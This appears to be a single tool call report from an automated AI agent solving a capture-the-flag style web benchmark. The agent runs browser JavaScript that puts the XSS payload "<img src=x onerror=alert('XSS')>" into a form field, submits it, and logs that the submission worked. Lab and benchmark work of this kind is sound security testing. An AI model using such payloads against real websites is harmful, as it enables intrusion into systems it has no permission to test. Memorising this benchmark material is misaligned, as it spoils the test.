# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Call ID**: 3N5EgU0qofGsSy1l1n4uTTULJ4b
- **Identifier**: browser_submit_form_payload

## Parameters

### Parsed Parameters (YAML)

``````````yaml
headless: "no"
js: (function(){var i=document.querySelector('input[name=name]'); if(!i) return JSON.stringify({error:'no input'}); i.value="<img src=x onerror=alert('XSS')>"; document.querySelector('form.box-form').submit(); return JSON.stringify({submitted:true, value:i.value});})()
op: eval
runtime_id: a74a492d-6e41-4a1b-8c54-674ae2e4b8fd
session: xss-verify
timeout: 25
``````````

## Execution Result Preview

``````````
RESULT:
{
  "operation": "eval",
  "operation_status": "completed",
  "retryable": false,
  "session": "xss-verify"
}

OBSERVATIONS:
[info] eval result:
{"submitted":true,"value":"<img src=x onerror=alert('XSS')>"}
[info] TIP: If the result contains CSS selectors (e.g. input[name='username'], #login-btn), use them directly:
[info]   op=fill target='input[name=username]' value='admin'
[info]   op=click target='button[type=submit]'
[info]   Or do everything in a single op=eval call: fill fields + click submit via JS for maximum efficiency.


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/aispace/1489_session_20261211_613f6/task_plan-taskcc057481-01a5-45e9-92bc-87d9dfd62062_漏洞利用取_flag_并沉淀风险/tool_calls/13_use_browser_browser_submit_form_payload/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/aispace/1489_session_20261211_613f6/task_plan-taskcc057481-01a5-45e9-92bc-87d9dfd62062_漏洞利用取_flag_并沉淀风险/tool_calls/13_use_browser_browser_submit_form_payload/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/aispace/1489_session_20261211_613f6/task_plan-taskcc057481-01a5-45e9-92bc-87d9dfd62062_漏洞利用取_flag_并沉淀风险/tool_calls/13_use_browser_browser_submit_form_payload/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/aispace/1489_session_20261211_613f6/task_plan-taskcc057481-01a5-45e9-92bc-87d9dfd62062_漏洞利用取_flag_并沉淀风险/tool_calls/13_use_browser_browser_submit_form_payload/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/aispace/1489_session_20261211_613f6/task_plan-taskcc057481-01a5-45e9-92bc-87d9dfd62062_漏洞利用取_flag_并沉淀风险/tool_calls/13_use_browser_browser_submit_form_payload/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/aispace/1489_session_20261211_613f6/task_plan-taskcc057481-01a5-45e9-92bc-87d9dfd62062_漏洞利用取_flag_并沉淀风险/tool_calls/13_use_browser_browser_submit_form_payload/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/aispace/1489_session_20261211_613f6/task_plan-taskcc057481-01a5-45e9-92bc-87d9dfd62062_漏洞利用取_flag_并沉淀风险/tool_calls/13_use_browser_browser_submit_form_payload/manifest.json)
